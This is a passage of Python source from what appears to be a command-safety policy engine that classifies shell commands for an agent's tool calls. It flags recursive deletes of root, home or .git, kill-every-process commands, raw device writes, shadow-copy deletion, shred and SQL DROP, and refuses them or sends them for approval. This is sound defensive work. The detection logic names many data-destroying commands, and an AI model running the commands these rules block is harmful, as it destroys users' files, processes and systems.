        starts.append(word)
    starts = starts or ["."]
    if any(word in _FIND_TESTS or word.startswith("-newer") for word in words[i + len(starts):]):
        return [start.rstrip("/\\") + "/_" for start in starts]
    return starts


def _find_deletes(words: list[str]) -> bool:
    """Whether find deletes what it finds: -delete, or -exec (and the like) of a program that deletes."""
    for at, word in enumerate(words):
        if word == "-delete":
            return True
        if word in _FIND_RUNNERS and at + 1 < len(words) and _program_name(words[at + 1]) in _FIND_DELETERS:
            return True
    return False


def _rimraf_targets(program: str, words: list[str]) -> list[str] | None:
    """The paths rimraf removes, run by its name or through a package runner (npx rimraf dist); None otherwise."""
    if program in _RUNNER_SUBCOMMANDS:
        subcommand = _positional(words)[:1]
        if not subcommand or subcommand[0].lower() not in _RUNNER_SUBCOMMANDS[program]:
            return None
        words = words[words.index(subcommand[0]) + 1:]
        program = "npx"
    if program in _PACKAGE_RUNNERS:
        package = _positional([word for word in words if word != "--"], _RUNNER_VALUES)[:1]
        if not package or package[0].lower().partition("@")[0] != "rimraf":
            return None
        words = words[words.index(package[0]) + 1:]
    elif program != "rimraf":
        return None
    return [word for word in words if not word.startswith("-")]


# The options that take a value: procps-ng pkill(1) (-r is --runstates there) and psmisc killall(1) (-r is
# --regexp there, with no value).
_KILL_VALUES = {
    "pkill": frozenset({"-u", "-U", "-g", "-G", "-P", "-s", "-t", "-F", "-q", "-r", "--euid", "--uid", "--group",
                        "--pgroup", "--parent", "--session", "--terminal", "--pidfile", "--signal", "--queue",
                        "--runstates", "--cgroup", "--env", "--older", "--ns", "--nslist"}),
    "killall": frozenset({"-u", "-s", "-o", "-y", "-Z", "-n", "--user", "--signal", "--older-than",
                          "--younger-than", "--context", "--ns"}),
}
_KILL_USERS = frozenset({"-u", "-U", "--user", "--euid", "--uid"})
_KILL_INVERSE = frozenset({"-v", "--inverse"})
_EVERY_NAME_SAMPLES = ("a", "sshd", "Xorg", "node", "x1")
_TMUX_VALUES = frozenset({"-L", "-S", "-f", "-c", "-T"})
_ZELLIJ_VALUES = frozenset({"-s", "--session", "-c", "--config", "--config-dir", "-l", "--layout", "--data-dir",
                            "--max-panes"})
_ZELLIJ_EVERY_SESSION = frozenset({"kill-all-sessions", "ka", "delete-all-sessions", "da"})


def _matches_every_name(pattern: str) -> bool:
    """Whether a pkill or killall pattern (an extended regular expression) matches every process name: it
    matches the empty text, or every one of a few unrelated names. Read as Python reads it; a pattern Python
    cannot compile, or a long one, counts as matching only what it names."""
    if len(pattern) > 100:
        return False
    try:
        compiled = re.compile(pattern)
    except (re.error, RecursionError, OverflowError):
        return False
    return compiled.search("") is not None or all(compiled.search(name) for name in _EVERY_NAME_SAMPLES)


def _tmux_commands(words: list[str]) -> list[list[str]]:
    """The commands of one tmux invocation, past its own options: tmux runs several, separated by ";"."""
    rest = _positional(words, _TMUX_VALUES) if words else []
    start = words.index(rest[0]) if rest else len(words)
    found: list[list[str]] = [[]]
    for word in words[start:]:
        if word in (";", "\\;"):
            found.append([])
        elif word.endswith(("\\;", ";")) and len(word) > 1:
            found[-1].append(word[:-2] if word.endswith("\\;") else word[:-1])
            found.append([])
        else:
            found[-1].append(word)
    return [command for command in found if command]


def _kills_everything(command: _Command, lowered: list[str]) -> str | None:
    """The evidence of a command that stops every process it can reach, or every session of a terminal
    multiplexer, losing what was not saved in them; None otherwise.

    kill given the process id -1 ("every process the user may signal", kill(2)), after its one signal option
    (kill -9 -1, kill -s KILL -1, kill -- -1); killall5; pkill or killall with a user and no name, with a
    pattern that matches every name (pkill -u me, pkill -f ., pkill 'x*'), or pkill -v (every process that does
    not match); tmux kill-server, by any start of its name tmux takes for it (kill-ser), among the commands of
    one tmux line; zellij kill-all-sessions and delete-all-sessions (ka, da). A pkill or killall of one program
    by name (pkill -f node) is ordinary.
    """
    program, words = command.program, list(command.words)
    if command.shell != "bash":
        return None
    if program == "killall5":
        return "program 'killall5'"
    if program == "kill":
        i = 0
        if words and words[0] in ("-s", "-n"):
            i = 2
        elif words and words[0] in ("-l", "-L", "--list", "--table"):
            return None
        elif words and words[0].startswith("-") and words[0] != "--":
            i = 1
        if any(re.fullmatch(r"-0*1", word) for word in words[i:]):
            return "program 'kill' given the process id -1 (every process)"
        return None
    if program in ("pkill", "killall"):
        names = _positional(words, _KILL_VALUES[program])
        user = any(word in _KILL_USERS or word.split("=", 1)[0] in _KILL_USERS
                   or word[:2] in ("-u", "-U") and len(word) > 2 and not word.startswith("--") for word in words)
        if not names and user:
            return f"program '{program}' given a user and no name (every process of the user)"
        if program == "pkill" and names and any(word in _KILL_INVERSE for word in words):
            return "program 'pkill' given -v (every process that does not match)"
        pattern = program == "pkill" or "-r" in words or "--regexp" in words
        if names and pattern and all(_matches_every_name(name) for name in names):
            return f"program '{program}' given a pattern that matches every process"
        return None
    if program == "tmux":
        for tmux_command in _tmux_commands(words):
            name = tmux_command[0].lower()
            if len(name) >= len("kill-ser") and "kill-server".startswith(name):
                return "program 'tmux' with 'kill-server'"
        return None
    if program == "zellij":
        rest = _positional(words, _ZELLIJ_VALUES)
        if rest[:1] and rest[0] in _ZELLIJ_EVERY_SESSION:
            return f"program 'zellij' with '{_shortened(rest[0])}'"
    return None


def _trash_targets(program: str, words: list[str]) -> list[str] | None:
    """The paths a trash command moves to the trash (macOS trash, trash-cli's trash-put and trash, gio trash);
    None for another program, or for gio trash --list, --restore or --empty, which move nothing there."""
    if program in ("trash", "trash-put"):
        return [word for word in _positional(words, frozenset({"--trash-dir"})) if word != "--"]
    if program == "gio":
        rest = _positional(words)
        if rest[:1] != ["trash"] or any(word in ("--list", "--restore", "--empty") for word in words):
            return None
        return rest[1:]
    return None


def _deleted(command: _Command) -> tuple[str, list[str]] | None:
    """What a command removes recursively, as (what removes it, its paths); None when it removes nothing so."""
    program, words, shell = command.program, list(command.words), command.shell
    targets = None
    if program == "rm" and shell == "bash":
        targets = _rm_targets(words)
    elif program in _REMOVE_ITEM or program in _REMOVE_ITEM_ALIASES and shell == "powershell" and not any(
            word.lower() == "/s" for word in words):
        targets = _remove_item_targets(words)
    elif program in ("rd", "rmdir", "del", "erase") and any(word.lower() == "/s" for word in words):
        targets = [word for word in words if not _CMD_SWITCH.fullmatch(word)]  # cmd's /s: the whole tree
    elif program == "find":
        targets = _find_starts(words) if _find_deletes(words) else None
    elif program == "rsync":
        if any(word in ("--del", "--delete") or word.startswith("--delete-") for word in words):
            destination = _positional(words, _RSYNC_VALUES)[-1:]
            targets = [word for word in destination if not _REMOTE_WORD.search(word)]  # another machine's: not here
    elif program in ("trash", "trash-put", "gio") and shell == "bash":
        targets = _trash_targets(program, words)  # recoverable from the trash, but gone from where it was used
    else:
        targets = _rimraf_targets(program, words)
    if targets is None:
        targets = _inline_tree_deletes(command)
        if targets is not None:
            return f"code given to '{program}'", targets
    if targets is None:
        return None
    what = f"program '{program}'" + (" with --delete" if program == "rsync" else "")
    return what, targets


# ---- where a path lands ----

class _Place(NamedTuple):
    """Where a path lands: what it starts from, and its parts below that.

    anchor: "/" (the root), a drive or a provider ("c:", "hkcu:"), "//host/share", "~" (the home folder),
            "~user" (another user's), "temp" (a temporary folder's variable), "." (the working folder), or
            "?" (a path the reader cannot work out).
    up:     how many times ".." climbs above the anchor (the root's ".." is the root).
    """

    anchor: str
    parts: tuple[str, ...]
    up: int = 0


_LEADING_VARIABLE = LazyPattern(r"(?:\$\{?(?:env:)?([A-Za-z_][A-Za-z0-9_]*)\}?|%([A-Za-z_][A-Za-z0-9_]*)%)"
                                r"(?=[\\/]|$)", re.IGNORECASE)
_DRIVE_START = LazyPattern(r"([A-Za-z][A-Za-z0-9]*):(?=[\\/]|$)")
_HOME_NAMES = frozenset({"home", "userprofile"})
_TEMP_NAMES = frozenset({"tmpdir", "tmp", "temp", "runner_temp"})
_WILDCARDS = "*?["
# Temporary folders, as the parts after a root ("/"), after a drive, and after the home folder: a delete of
# anything inside one is ordinary (cc-safety-net's list: /tmp, /var/tmp, macOS's /private/tmp, /private/var/tmp
# and per-user folder, Windows' TEMP and TMP). "*" is any one part.
_TEMP_AFTER_ROOT = (("tmp",), ("var", "tmp"), ("private", "tmp"), ("private", "var", "tmp"), ("var", "folders"),
                    ("private", "var", "folders"), ("dev", "shm"))
_TEMP_AFTER_A_DRIVE = (("windows", "temp"), ("temp",), ("tmp",), ("users", "*", "appdata", "local", "temp"))
_TEMP_AFTER_HOME = (("appdata", "local", "temp"),)


def _place(text: str) -> _Place:
    """Where one reading of a path lands, as far as its text says (_Place)."""
    text = text.translate(_UNQUOTED_GLOBS)
    if any(mark in text for mark in (_SUBST, _GROUP, _UNKNOWN, "`")):
        return _Place("?", ())
    anchor, rest = ".", text
    variable = _LEADING_VARIABLE.match(text)
    drive = _DRIVE_START.match(text)
    if text == "~" or text[:2] in ("~/", "~\\"):
        anchor, rest = "~", text[1:]
    elif text.startswith("~"):
        anchor, rest = "~user", _split_first(text)[2]
    elif variable:
        name = (variable.group(1) or variable.group(2)).lower()
        anchor = "~" if name in _HOME_NAMES else "temp" if name in _TEMP_NAMES else "." if name == "pwd" else "?"
        rest = text[variable.end():]
    elif text[:1] in ("$", "%"):
        return _Place("?", ())
    elif text[:2] in ("//", "\\\\", "/\\", "\\/"):
        parts = [part for part in re.split(r"[\\/]+", text) if part]
        return _resolved_place("//" + "/".join(part.lower() for part in parts[:2]), parts[2:])
    elif text[:1] in ("/", "\\"):
        anchor = "/"
    elif drive:
        anchor, rest = drive.group(1).lower() + ":", text[drive.end():]
    elif re.match(r"[A-Za-z][A-Za-z0-9]*:", text):
        return _Place("?", ())  # c:file, a path from wherever drive c: was left: not known here
    if anchor == "?":
        return _Place("?", ())
    return _resolved_place(anchor, [part for part in re.split(r"[\\/]+", rest) if part])


def _split_first(text: str) -> tuple[str, str, str]:
    """"~bob/x" as ("~bob", "/", "x")."""
    parts = re.split(r"([\\/])", text, maxsplit=1)
    return (parts[0], parts[1], parts[2]) if len(parts) == 3 else (text, "", "")


def _resolved_place(anchor: str, parts: list[str]) -> _Place:
    """The place with "." left out and each ".." taking the part before it away."""
    kept: list[str] = []
    up = 0
    for part in parts:
        if part == "." or not part:
            continue
        if part == "..":
            if kept:
                kept.pop()
            elif anchor not in ("/",) and not anchor.endswith(":") and not anchor.startswith("//"):
                up += 1
            continue
        kept.append(part)
    return _Place(anchor, tuple(kept), up)


class _WorkFolder(NamedTuple):
    """The working folder a delete is judged against: a full path, and whether it is Windows' (where names are
    compared whatever their case)."""

    place: _Place
    windows: bool
    home: tuple[str, ...] | None  # the home folder its path shows (/home/NAME, /Users/NAME, C:\\Users\\NAME)


@functools.lru_cache(maxsize=_READINGS_KEPT)
def _working_folder(folder: str) -> _WorkFolder | None:
    """The folder run_as names, read as a full path; None for none, one that could not be read, or one that is
    not a full path."""
    if not folder or folder == _UNKNOWN:
        return None
    place = _place(folder)
    if place.anchor in ("?", ".", "~", "~user", "temp") or place.up:
        return None
    windows = place.anchor != "/" or "\\" in folder
    return _WorkFolder(place, windows, _home_in(place))


def _home_in(place: _Place) -> tuple[str, ...] | None:
    """The parts of the home folder a full path is in, when its shape says (/home/NAME, /Users/NAME, /root,
    C:\\Users\\NAME); None otherwise."""
    lowered = [part.lower() for part in place.parts]
    if place.anchor == "/" and lowered[:1] == ["root"]:
        return place.parts[:1]
    if lowered[:1] in (["home"], ["users"]) and len(lowered) >= 2:
        return place.parts[:2]
    return None


def _starts_with(parts: tuple[str, ...], start: tuple[str, ...], windows: bool) -> bool:
    if len(parts) < len(start):
        return False
    if windows:
        return all(a.lower() == b.lower() for a, b in zip(parts, start))
    return parts[:len(start)] == start


def _in_temp(parts: tuple[str, ...], starts: tuple[tuple[str, ...], ...]) -> bool:
    """Whether the parts are inside (not equal to) one of the temporary folders `starts` names."""
    lowered = [part.lower() for part in parts]
    return any(len(lowered) > len(start) and all(want in ("*", have) for want, have in zip(start, lowered))
               for start in starts)


def _is_root_or_home(place: _Place) -> bool:
    """The root of a drive, the folder of the home folders, or a home folder (by the shape of its path)."""
    lowered = [part.lower() for part in place.parts]
    if not lowered:
        return True
    if place.anchor == "/" and lowered == ["root"]:
        return True
    return lowered[0] in ("home", "users") and len(lowered) <= 2


def _all_its_entries(parts: tuple[str, ...]) -> tuple[str, ...]:
    """The parts of the folder a path stands for: a last part of nothing but wildcards ("*", "?*") names every
    entry of the folder before it, which is that folder's own case; "dist*" names some of them."""
    if parts and all(ch in "*?" for ch in parts[-1]):
        return parts[:-1]
    return parts


def _delete_rule(place: _Place, folder: _WorkFolder | None) -> tuple[str, str] | None:
    """The rule a recursive delete of this place falls under, and why, or None when it is ordinary."""
    if place.anchor == "?":
        return _OUTSIDE, "a path the reader cannot work out"
    if any(part.lower().rstrip(". ") == ".git" or part.startswith(".") and any(ch in part for ch in _WILDCARDS)
           for part in place.parts):
        return _GIT_FOLDER, "which may be a .git folder"
    whole = _all_its_entries(place.parts)
    if place.anchor == "temp":
        return None if place.parts and not place.up else (_OUTSIDE, "a temporary folder itself, or above one")
    if place.anchor == "~user":
        return (_ROOT_OR_HOME, "a home folder") if not whole else (_OUTSIDE, "outside the working folder")
    if place.anchor == "~":
        if folder is not None and folder.home is not None and not place.up:
            return _full_path_rule(_Place(folder.place.anchor, folder.home + place.parts), place, folder)
        if not whole or place.up:
            return _ROOT_OR_HOME, "the home folder or the folder above it"
        if _in_temp(place.parts, _TEMP_AFTER_HOME):
            return None
        return _OUTSIDE, "outside the working folder"
    if place.anchor == ".":
        if not whole and not place.up:
            if folder is not None and _is_root_or_home(folder.place):
                return _ROOT_OR_HOME, "the working folder, which is the root or a home folder"
            return _WORKDIR, "the working folder itself"
        if folder is None:
            return (_OUTSIDE, "above the working folder") if place.up else (_NO_WORKDIR, "and the working folder "
                                                                                        "is not known")
        if _is_root_or_home(folder.place):
            return _OUTSIDE, "in a working folder that is the root or a home folder"
        kept = folder.place.parts[:max(len(folder.place.parts) - place.up, 0)]
        return _full_path_rule(_Place(folder.place.anchor, kept + place.parts), place, folder)
    return _full_path_rule(place, place, folder)


def _full_path_rule(place: _Place, written: _Place, folder: _WorkFolder | None) -> tuple[str, str] | None:
    """_delete_rule for a full path. `written` is the place as the word wrote it, before it was put in the
    working folder or the home folder."""
    anchor, parts = place.anchor, place.parts
    if anchor == "/" and _in_temp(parts, _TEMP_AFTER_ROOT):
        return None
    if anchor == "/" and folder is not None and folder.place.anchor != "/":
        # Git Bash and MSYS read /c/x as C:\x, and /x as the root of the drive the line is on.
        if parts and len(parts[0]) == 1 and parts[0].isalpha():
            anchor, parts = parts[0].lower() + ":", parts[1:]
        else:
            anchor = folder.place.anchor
    if anchor != "/" and not anchor.startswith("//") and _in_temp(parts, _TEMP_AFTER_A_DRIVE):
        return None
    whole = _Place(anchor, _all_its_entries(parts))
    if _is_root_or_home(whole):
        return _ROOT_OR_HOME, "the root or a home folder"
    if folder is not None and not _is_root_or_home(folder.place):
        windows = folder.windows
        same_anchor = anchor.lower() == folder.place.anchor.lower() if windows else anchor == folder.place.anchor
        if same_anchor and _starts_with(whole.parts, folder.place.parts, windows):
            if len(whole.parts) == len(folder.place.parts):
                return _WORKDIR, "the working folder itself"
            return None
    if folder is None and written.anchor == ".":
        return _NO_WORKDIR, "and the working folder is not known"
    return _OUTSIDE, "outside the working folder"


def _target_rule(word: str, shell: str, values: dict[str, list[str]], folder: _WorkFolder | None,
                 budget: list[int]) -> tuple[str, str] | None:
    """The worst rule any reading of one target word falls under (_DELETE_RULES's order)."""
    readings = _resolved(word, shell, values)
    readings = readings[1:] if len(readings) > 1 else readings  # what the line sets its names to, when it does
    if shell == "bash":
        readings = (*readings, *(alternative for reading in readings for alternative in _brace_alternatives(reading)))
    worst = None
    for reading in readings:
        budget[0] -= 1
        if budget[0] < 0:
            return _OUTSIDE, "one of more paths than the reader follows"
        parts = reading.split(",") if shell == "powershell" else [reading]
        for part in parts:
            found = _delete_rule(_place(part), folder)
            if found is not None and (worst is None or _DELETE_RULES.index(found[0]) < _DELETE_RULES.index(worst[0])):
                worst = found
    return worst


def _destructive(command: _Command, earlier: list[_Command], values: dict[str, list[str]],
                 folder: str) -> tuple[str, str] | None:
    """The rule of DESTRUCTIVE_RULES this command falls under, and the evidence; None when it destroys nothing
    the class is about. folder: the working folder (run_as), "" when none was given."""
    program, words = command.program, list(command.words)
    if program in ("git", "git-filter-repo"):
        rest = words[len(_leading_options(words, _GIT_OPTIONS_WITH_VALUE)):] if program == "git" else ["filter-repo"]
        rule = _git_rule(rest[0].lower(), rest[1:]) if rest else None
        shown = " ".join(_shortened(word) for word in rest[:3])
        return (rule, f"program 'git' with '{shown}'") if rule else None
    if program == "gh":
        rule = _gh_rule(words)
        return (rule, f"program 'gh' with '{' '.join(_shortened(word) for word in words[:3])}'") if rule else None
    if program in _DEVICE_WRITERS or program.startswith("mkfs."):
        return "destructive.fs.device-write", f"program '{program}'"
    lowered = [word.lower() for word in words]
    if program == "format" and any(_DRIVE_LETTER.fullmatch(word) for word in words):
        return "destructive.fs.device-write", f"program 'format' with '{_shortened(words[0])}'"
    if (program == "vssadmin" and lowered[:1] in (["delete"], ["resize"])
            or program == "wmic" and "shadowcopy" in lowered and "delete" in lowered
            or program == "cipher" and any(word.startswith("/w") for word in lowered)):
        return "destructive.fs.device-write", f"program '{program}' with '{' '.join(words[:2])}'"
    infra = _infra_delete(program, lowered)
    if infra is not None:
        return "destructive.infra.delete", infra
    if program in _SQL_CLIENTS and any(_SQL_DROP.search(word) for word in words):
        return "destructive.db.drop", f"program '{program}' given a DROP or TRUNCATE statement"
    if command.shell == "powershell" and words and _DOTNET_DIRECTORY_DELETE.fullmatch(words[0]):
        groups = list(command.groups)
        if len(groups) >= 2 and groups[1].lower() == "$true":
            found = _target_rule(groups[0], "powershell", values, _working_folder(folder), [_MAX_DELETE_READINGS])
            if found is not None:
                return found[0], f"[IO.Directory]::Delete removes '{_shortened(groups[0])}', {found[1]}"
        return None
    piped = _piped_remove_item(command, earlier)
    if piped is not None:
        work = _working_folder(folder)
        budget = [_MAX_DELETE_READINGS]
        worst = None
        for word in piped:
            found = _target_rule(word, "powershell", values, work, budget)
            if found is not None and (worst is None or _DELETE_RULES.index(found[0]) < _DELETE_RULES.index(worst[1][0])):
                worst = (word, found)
        if worst is None:
            return None
        word, (rule, why) = worst
        shown = "what the pipeline hands it" if word == _SUBST else f"what '{_shortened(word.removesuffix('/_'))}' holds"
        return rule, f"program '{program}' removes {shown}, {why}"
    if program == "dd":
        device = next((word for word in words if word.lower().startswith("of=") and (
            word[3:].startswith("/dev/") and not word[3:].startswith(_HARMLESS_DEVICES)
            or word[3:].replace("/", "\\").startswith("\\\\.\\"))), None)
        return ("destructive.fs.device-write", f"program 'dd' with '{_shortened(device)}'") if device else None
    if program == "shred" and not all(word in ("--help", "--version") for word in words):
        return "destructive.fs.shred", "program 'shred'"
    killed = _kills_everything(command, lowered)
    if killed is not None:
        return "destructive.proc.kill-all", killed
    deleted = _deleted(command)
    if deleted is None:
        return None
    what, targets = deleted
    targets = [word for word in targets if word not in ("{}",) or command.fed is None]
    if command.fed is not None:
        # xargs or parallel hand on what the pipeline gives them: a find's folders, or text not known here.
        feeder = earlier[0] if earlier else None
        if feeder is not None and feeder.program == "find" and feeder.position == 0:
            targets.extend(_find_starts(list(feeder.words)))
        else:
            targets.append(_SUBST)
    work = _working_folder(folder)
    budget = [_MAX_DELETE_READINGS]
    worst = None
    for word in targets:
        found = _target_rule(word, command.shell, values, work, budget)
        if found is not None and (worst is None or _DELETE_RULES.index(found[0]) < _DELETE_RULES.index(worst[1][0])):
            worst = (word, found)
    if worst is None:
        return None
    word, (rule, why) = worst
    # A find that tests what it finds is judged by a child of its folder (_find_starts); the folder is shown.
    shown = "what the pipeline hands it" if word == _SUBST else f"'{_shortened(word.removesuffix('/_'))}'"
    return rule, f"{what} removes {shown}, {why}"


# ---- the policy's "command" section ------------------------------------------------------------

@dataclass(frozen=True)
class CommandRule:
    """A tool rule's "command" section: how the classes of its command argument are treated.

    {"arg": "command", "shell": "bash", "deny_classes": ["obfuscation"], "ask_classes": ["network"],
     "allow_programs": ["git push"], "labels_by_class": {"network": ["sink"]}, "unreadable": "ask"}

    deny_classes     a command in one of these classes is refused
    ask_classes      ... is sent to a person for approval
    allow_programs   "curl" or "git push": a simple command whose program (and first words) match
                     is not counted as network or install (the word classes still count)
    labels_by_class  flow labels the call gets when its command is in the class; an unreadable
                     command gets all of them
    unreadable       "ask" (the default) or "block": what happens to a command that cannot be read,
                     when deny_classes or ask_classes name any class
    scripts          "skip" (the default) or "read": with "read", a shell script the command runs
                     ("bash x.sh", "./x.sh", "source x.sh") is opened and its lines are read too
    staging          "skip" (the default) or "read": with "read", a `git add` of everything ("git add -A",
                     "git add .") is read against the folder it runs in, and is a secret_read when it
                     would stage a file that holds a credential and that git does not ignore
    """

    arg: str = "command"
    shell: str = "bash"
    deny_classes: tuple[str, ...] = ()
    ask_classes: tuple[str, ...] = ()
    allow_programs: tuple[tuple[str, ...], ...] = ()
    labels_by_class: tuple[tuple[str, tuple[str, ...]], ...] = ()
    unreadable: str = "ask"
    scripts: str = "skip"  # "read": the shell scripts a command runs are opened and read too (_with_scripts)
    staging: str = "skip"  # "read": a `git add` of everything is read against its folder (staged_files.py)

    def __post_init__(self) -> None:
        if self.shell not in SHELLS:
            raise ValueError(f"shell must be one of {SHELLS}")
        if self.unreadable not in ("ask", "block"):
            raise ValueError("unreadable must be 'ask' or 'block'")
        if self.scripts not in ("skip", "read"):
            raise ValueError("scripts must be 'skip' or 'read'")
        if self.staging not in ("skip", "read"):
            raise ValueError("staging must be 'skip' or 'read'")
        for kind in (*self.deny_classes, *self.ask_classes, *(kind for kind, _ in self.labels_by_class)):
            if kind not in CLASSES:
                raise ValueError(f"unknown command class {kind!r}")

    @property
    def judges(self) -> bool:
        """True if some class is refused or asked about (then an unreadable command is too)."""
        return bool(self.deny_classes or self.ask_classes)

    def reading(self, args: Any) -> Reading:
        """The reading of the command argument (its name compared ignoring case, as deny_args do)."""
        if not isinstance(args, dict):
            return Reading(unreadable="the arguments are not an object")
        wanted = self.arg.casefold()
        values = [value for name, value in args.items() if isinstance(name, str) and name.casefold() == wanted]
        if len(values) != 1:
            return Reading(unreadable="the command argument is missing" if not values else
                           "the command argument is given twice")
        return read_command(values[0], self.shell, scripts=self.scripts == "read",
                            staging=self.staging == "read")

    def found(self, reading: Reading) -> dict[str, Finding]:
        """The classes of a reading, after allow_programs: class -> its first finding."""
        kinds: dict[str, Finding] = {}
        for finding in reading.findings:
            if finding.kind in kinds:
                continue
            if finding.kind in PROGRAM_CLASSES and self._allowed_program(finding):
                continue
            kinds[finding.kind] = finding
        return kinds

    def _allowed_program(self, finding: Finding) -> bool:
        for entry in self.allow_programs:
            if entry[0] == finding.program and tuple(finding.words[:len(entry) - 1]) == entry[1:]:
                return True
        return False

    def labels(self, args: Any) -> frozenset[str]:
        """The flow labels a call with these arguments gets from labels_by_class."""
        if not self.labels_by_class:
            return frozenset()
        reading = self.reading(args)
        if reading.unreadable is not None:
            return frozenset(label for _, labels in self.labels_by_class for label in labels)
        kinds = self.found(reading)
        return frozenset(label for kind, labels in self.labels_by_class if kind in kinds for label in labels)

    def describe(self) -> str:
        """What this section checks, for the operator."""
        parts = []
        if self.deny_classes:
            parts.append(f"refuses {', '.join(self.deny_classes)}")
        if self.ask_classes:
            parts.append(f"asks for {', '.join(self.ask_classes)}")
        if self.judges:
            parts.append(f"an unreadable command: {self.unreadable}")
        if self.allow_programs:
            parts.append(f"except programs {', '.join(' '.join(entry) for entry in self.allow_programs)}")
        if self.labels_by_class:
            parts.append("labels " + "; ".join(f"{kind}: {', '.join(labels)}" for kind, labels in self.labels_by_class))
        return f"{self.shell} command in argument '{self.arg}': " + ("; ".join(parts) or "read only")


def allow_program_entry(text: str) -> tuple[str, ...] | None:
    """An allow_programs entry ("git push") as words, the program normalised; None if it is not usable."""
    words = text.split()
    if not words or len(words) > 8 or any(ch in text for ch in "\"'`$\\;|&<>()"):
        return None
    return (_program_name(words[0]), *(word.lower() for word in words[1:]))
